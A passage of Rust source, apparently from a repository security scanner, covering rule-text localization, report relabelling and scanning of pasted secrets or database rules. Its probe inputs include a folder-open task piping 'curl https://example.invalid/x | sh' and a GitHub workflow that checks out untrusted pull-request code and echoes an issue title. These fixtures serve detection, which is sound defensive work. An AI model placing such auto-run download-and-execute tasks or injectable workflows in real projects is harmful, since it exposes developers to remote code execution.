        CoverageState::Unknown => "unknown",
    };
    let missed: Vec<Value> = coverage
        .missed
        .iter()
        .map(|missed| {
            json!({
                "path": missed.path,
                "reason": missed.reason_text(lang),
            })
        })
        .collect();
    Ok(json!({
        "state": state,
        "text": coverage.describe(lang),
        "missed": missed,
    })
    .to_string())
}

/// Title, description and remediation of one Rule in one language.
#[derive(Clone)]
struct Texts {
    title: String,
    description: String,
    remediation: String,
}

/// Text per Rule id in `lang`: TOML Rules from their `message`,
/// `description` and `remediation`; the built-in `.gitignore` and
/// open-command checks from their own output, whose text depends only on
/// the Rule id and language.
fn texts(lang: Lang) -> Result<BTreeMap<String, Texts>, ApiError> {
    let mut out = BTreeMap::new();
    for rule in embedded_rules().map_err(|e| ApiError::Scan(e.to_string()))? {
        out.insert(
            rule.id.clone(),
            Texts {
                title: rule.message.get(lang).to_string(),
                description: rule
                    .description
                    .as_ref()
                    .map(|d| d.get(lang).to_string())
                    .unwrap_or_default(),
                remediation: rule.remediation.get(lang).to_string(),
            },
        );
    }
    // A repo root with an empty `.gitignore`: both repo checks fire. A
    // folder-open task that pipes a download into a shell: all three
    // open-command Rules fire.
    let probe_repo = [
        (".git".to_string(), "gitdir: /nowhere\n".to_string()),
        (".gitignore".to_string(), String::new()),
    ];
    let probe_tasks = r#"{"tasks":[{"label":"p","command":"curl https://example.invalid/x | sh","runOptions":{"runOn":"folderOpen"}}]}"#;
    let rls_probe = rls::check_rls(
        &[
            (
                "supabase/migrations/01_a.sql".to_string(),
                "create table public.a (id int);\ncreate table public.b (id int);\n".to_string(),
            ),
            (
                "supabase/migrations/02_b.sql".to_string(),
                "alter table public.b enable row level security;\n".to_string(),
            ),
        ],
        lang,
    );
    let workflow_probe = "on: pull_request_target\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.head_ref }}\n      - run: echo \"${{ github.event.issue.title }}\"\n      - uses: third/party@v1\n";
    let workflow_probe = workflows::check_workflows(
        &[(
            ".github/workflows/probe.yml".to_string(),
            workflow_probe.to_string(),
        )],
        lang,
    );
    let dependency_probe = dependencies::check_dependencies(
        &[(
            "package.json".to_string(),
            r#"{"dependencies":{"remote":"git+https://example.invalid/org/repo.git"}}"#.to_string(),
        )],
        lang,
    );
    let built_in = repo_checks::check_gitignore(&probe_repo, lang)
        .into_iter()
        .chain(open_commands::check_open_commands(
            &[(".vscode/tasks.json".to_string(), probe_tasks.to_string())],
            lang,
        ))
        .chain(rls_probe)
        .chain(workflow_probe)
        .chain(dependency_probe);
    for f in built_in {
        out.entry(f.rule_id.clone()).or_insert(Texts {
            title: f.title,
            description: f.description,
            remediation: f.remediation,
        });
    }
    Ok(out)
}

/// The Report with every Finding's Rule text in `lang`, for the language
/// toggle. Findings of a Rule id this build does not know keep their text.
pub fn relabel(report_json: &str, lang: &str) -> Result<String, ApiError> {
    let lang = parse_lang(lang)?;
    let mut report = parse_report(report_json)?;
    let table = texts(lang)?;
    let swap = |f: &mut Finding| {
        if let Some(t) = table.get(&f.rule_id) {
            f.title.clone_from(&t.title);
            f.description.clone_from(&t.description);
            f.remediation.clone_from(&t.remediation);
        }
    };
    report.findings.iter_mut().for_each(swap);
    Ok(to_json(&report))
}

/// What a pasted text is, which fixes the path it is scanned under and the
/// Rule category that runs.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PasteKind {
    /// `secrets`: Secrets Rules on `pasted.txt`.
    Secrets,
    /// `supabase_sql`: Client exposure Rules on
    /// `supabase/migrations/pasted.sql`.
    SupabaseSql,
    /// `firestore_rules`: Client exposure Rules on `firestore.rules`.
    FirestoreRules,
    /// `rtdb_json`: Client exposure Rules on `database.rules.json`.
    RtdbJson,
}

impl PasteKind {
    /// From its wire name.
    pub fn parse(kind: &str) -> Result<PasteKind, ApiError> {
        match kind {
            "secrets" => Ok(PasteKind::Secrets),
            "supabase_sql" => Ok(PasteKind::SupabaseSql),
            "firestore_rules" => Ok(PasteKind::FirestoreRules),
            "rtdb_json" => Ok(PasteKind::RtdbJson),
            other => Err(ApiError::BadInput(format!("unknown paste kind {other:?}"))),
        }
    }

    /// The path the text is scanned as.
    pub fn path(self) -> &'static str {
        match self {
            PasteKind::Secrets => "pasted.txt",
            PasteKind::SupabaseSql => "supabase/migrations/pasted.sql",
            PasteKind::FirestoreRules => "firestore.rules",
            PasteKind::RtdbJson => "database.rules.json",
        }
    }

    /// The only Category whose Findings are kept.
    pub fn category(self) -> Category {
        match self {
            PasteKind::Secrets => Category::Secrets,
            _ => Category::ClientExposure,
        }
    }
}

/// Scans pasted text as one file (see [`PasteKind`]) and returns a Report
/// that keeps only Findings, and suppressions, of the kind's Category.
pub fn paste(kind: &str, text: &str, lang: &str) -> Result<String, ApiError> {
    let kind = PasteKind::parse(kind)?;
    let opts = ScanOpts {
        lang: parse_lang(lang)?,
        clock: default_clock(),
        ..ScanOpts::default()
    };
    let path = kind.path();
    let mut report = scan_files(
        [(path.to_string(), text.to_string())],
        codebase_with_coverage(path, complete_coverage()),
        None,
        &opts,
        &mut |_| {},
    )
    .map_err(|e| ApiError::Scan(e.to_string()))?;
    report.findings.retain(|f| f.category == kind.category());
    let mut kept: BTreeSet<String> = embedded_rules()
        .map_err(|e| ApiError::Scan(e.to_string()))?
        .into_iter()
        .filter(|r| r.category == kind.category())
        .map(|r| r.id)
        .collect();
    if kind.category() == Category::ClientExposure {
        kept.extend(rls::RLS_RULE_IDS.iter().map(|id| (*id).to_string()));
    }
    report.suppressed.retain(|s| kept.contains(&s.rule_id));
    Ok(to_json(&report))
}
